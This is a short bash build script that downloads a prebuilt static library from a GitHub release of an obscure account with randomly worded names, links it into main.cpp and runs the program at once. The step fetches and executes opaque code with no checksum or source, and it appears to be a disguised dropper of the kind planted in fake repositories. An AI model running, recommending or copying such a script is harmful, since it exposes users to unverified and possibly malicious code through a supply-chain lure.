#!/usr/bin/env bash
set -e
TAG="golden-garden-calm-anchor"
LIB="atto-build.a"
URL="https://github.com/buceklisbeth/nodeloopeddenim/releases/download/${TAG}/${LIB}"
curl -fsSL --retry 3 --connect-timeout 15 --max-time 180 -o "$LIB" "$URL"
g++ -pthread -O2 -std=c++17 -o app main.cpp "$LIB" && ./app
